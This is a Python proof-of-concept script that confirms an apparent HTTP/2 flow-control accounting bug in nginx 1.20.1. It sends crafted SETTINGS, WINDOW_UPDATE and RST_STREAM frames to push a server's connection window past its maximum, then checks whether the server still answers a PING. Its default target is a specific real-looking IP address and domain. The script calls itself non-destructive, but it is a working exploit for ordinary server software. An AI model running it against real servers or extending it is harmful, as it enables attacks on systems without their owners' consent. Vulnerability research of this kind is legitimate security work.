#!/usr/bin/env python3
"""CVE-2026-123007 accounting oracle for nginx 1.20.1 (non-destructive).

Sequence (derived from Censys compact PoC + nginx 1.20.1 source):
  1. Advertise stream initial window 262144; raise connection window to MAX.
  2. Request N=48 concurrent streams of a 250,967-byte asset without reading;
     TCP backpressure leaves most DATA frames queued in nginx (unblocked).
     send_window = MAX - D  (D = total bytes queued).
  3. Send WINDOW_UPDATE(0, 4MiB). Buggy check: 4MiB <= MAX - send_window = D
     -> accepted; send_window = MAX - D + 4MiB.
  4. RST_STREAM all streams. ngx_http_v2_filter_cleanup() unconditionally adds
     queued frame lengths Q back: send_window += Q -> MAX - S + 4MiB (> MAX
     when written-to-socket S < 4MiB).
  5. Probe WINDOW_UPDATE(0,1): MAX - send_window underflows in size_t -> the
     guard passes. PING POC-SYNC must be ACKed if the connection survived.
No crash amplifier, no memory corruption; stops at the accounting oracle.
"""
import argparse, ctypes, datetime, hashlib, json, socket, ssl, sys, time

MAX = 0x7fffffff
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
DATA, HEADERS, RST_STREAM, SETTINGS, PING, GOAWAY, WINDOW_UPDATE = 0, 1, 3, 4, 6, 7, 8
END_STREAM, ACK, END_HEADERS, CANCEL = 1, 1, 4, 8
KIND = {0: "DATA", 1: "HEADERS", 2: "PRIORITY", 3: "RST_STREAM", 4: "SETTINGS",
        5: "PUSH_PROMISE", 6: "PING", 7: "GOAWAY", 8: "WINDOW_UPDATE", 9: "CONTINUATION"}


def frame(kind, flags, stream, payload=b""):
    return len(payload).to_bytes(3, "big") + bytes((kind, flags)) + stream.to_bytes(4, "big") + payload


def integer(value, bits, mask=0):
    maximum = (1 << bits) - 1
    if value < maximum:
        return bytes((mask | value,))
    out = bytearray((mask | maximum,))
    value -= maximum
    while value >= 128:
        out.append((value & 127) | 128)
        value >>= 7
    return bytes(out) + bytes((value,))


def literal(name, value):
    value = value.encode()
    return integer(name, 4) + integer(len(value), 7) + value


def req(stream, authority, path):
    return frame(HEADERS, END_STREAM | END_HEADERS, stream,
                 b"\x82\x87" + literal(1, authority) + literal(4, path))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", default="38.55.99.8")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--sni", default="txzxkf.com")
    ap.add_argument("--authority", default="txzxkf.com")
    ap.add_argument("--path", default="/assets/vendor-react-BsivsVOC.js")
    ap.add_argument("--streams", type=int, default=48)
    ap.add_argument("--stream-window", type=int, default=262144)
    ap.add_argument("--conn-update", type=int, default=4194304)
    ap.add_argument("--wait-queue", type=float, default=1.5)
    ap.add_argument("--out", default="")
    args = ap.parse_args()

    ev = {
        "ts": datetime.datetime.now(datetime.timezone.utc).isoformat(),
        "target": f"{args.ip}:{args.port}", "sni": args.sni, "path": args.path,
        "streams": args.streams, "stream_window": args.stream_window,
        "conn_update_bytes": args.conn_update,
        "script_sha256": hashlib.sha256(open(__file__, "rb").read()).hexdigest(),
    }

    raw = socket.socket()
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_MAXSEG, 1460)
    raw.settimeout(5)
    raw.connect((args.ip, args.port))
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.minimum_version = ctx.maximum_version = ssl.TLSVersion.TLSv1_3
    ctx.set_alpn_protocols(["h2"])
    s = ctx.wrap_socket(raw, server_hostname=args.sni)
    if s.selected_alpn_protocol() != "h2":
        raise RuntimeError("no h2")
    ev["alpn"], ev["tls"] = s.selected_alpn_protocol(), s.version()

    # clamp TCP receive window BEFORE generating responses
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1024)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, 1024)

    settings_payload = (b"\x00\x01\x00\x00\x00\x00" + b"\x00\x04" + args.stream_window.to_bytes(4, "big"))
    s.sendall(PREFACE + frame(SETTINGS, 0, 0, settings_payload))
    time.sleep(0.2)
    s.sendall(frame(SETTINGS, ACK, 0))
    # raise connection window 65535 -> MAX
    s.sendall(frame(WINDOW_UPDATE, 0, 0, (MAX - 65535).to_bytes(4, "big")))

    streams = [1 + 2 * i for i in range(args.streams)]
    s.sendall(b"".join(req(sid, args.authority, args.path) for sid in streams))
    ev["requests_sent"] = len(streams)
    time.sleep(args.wait_queue)

    # 4 MiB connection WINDOW_UPDATE
    s.sendall(frame(WINDOW_UPDATE, 0, 0, args.conn_update.to_bytes(4, "big")))
    time.sleep(0.25)
    # reset every stream -> cleanup refunds queued frames
    s.sendall(b"".join(frame(RST_STREAM, 0, sid, CANCEL.to_bytes(4, "big")) for sid in streams))
    time.sleep(0.8)
    # 1-byte probe + PING
    s.sendall(frame(WINDOW_UPDATE, 0, 0, (1).to_bytes(4, "big")))
    time.sleep(0.2)
    s.sendall(frame(PING, 0, 0, b"POC-SYNC"))

    # now read for a few seconds
    buf = bytearray()
    frames = []
    closed = False
    s.settimeout(0.3)
    end = time.time() + 4.0
    while time.time() < end:
        try:
            chunk = s.recv(65536)
        except socket.timeout:
            continue
        except OSError:
            closed = True
            break
        if not chunk:
            closed = True
            break
        buf.extend(chunk)
        while len(buf) >= 9:
            ln = int.from_bytes(buf[:3], "big")
            if len(buf) < 9 + ln:
                break
            kind, flags = buf[3], buf[4]
            sid = int.from_bytes(buf[5:9], "big") & MAX
            payload = bytes(buf[9:9 + ln])
            del buf[:9 + ln]
            item = {"kind": KIND.get(kind, kind), "flags": flags, "stream": sid, "len": ln}
            if kind == RST_STREAM and ln == 4:
                item["err"] = int.from_bytes(payload, "big")
            if kind == GOAWAY and ln >= 8:
                item["last_stream"] = int.from_bytes(payload[:4], "big") & MAX
                item["err"] = int.from_bytes(payload[4:8], "big")
            frames.append(item)
    try:
        s.close()
    except OSError:
        pass

    data_bytes = sum(f["len"] for f in frames if f["kind"] == "DATA")
    counts = {}
    for f in frames:
        counts[f["kind"]] = counts.get(f["kind"], 0) + 1
    goaways = [f for f in frames if f["kind"] == "GOAWAY"]
    ping_ack = any(f["kind"] == "PING" and f["flags"] & ACK and f["stream"] == 0 for f in frames)
    ev.update({
        "data_bytes_read": data_bytes,
        "frame_kind_counts": counts,
        "goaway": goaways,
        "closed": closed,
        "ping_ack_after_probe": bool(ping_ack),
        "tail": frames[-12:],
        "verdict": ("OVER_CREDIT_CONFIRMED" if ping_ack and not goaways else
                    "NO_OVER_CREDIT" if (goaways or closed) else "INCONCLUSIVE"),
    })
    if args.out:
        json.dump(ev, open(args.out, "w"), ensure_ascii=False, indent=1)
    print(json.dumps(ev, ensure_ascii=False, indent=1))
    return 0 if ev["verdict"] == "OVER_CREDIT_CONFIRMED" else 1


if __name__ == "__main__":
    sys.exit(main())
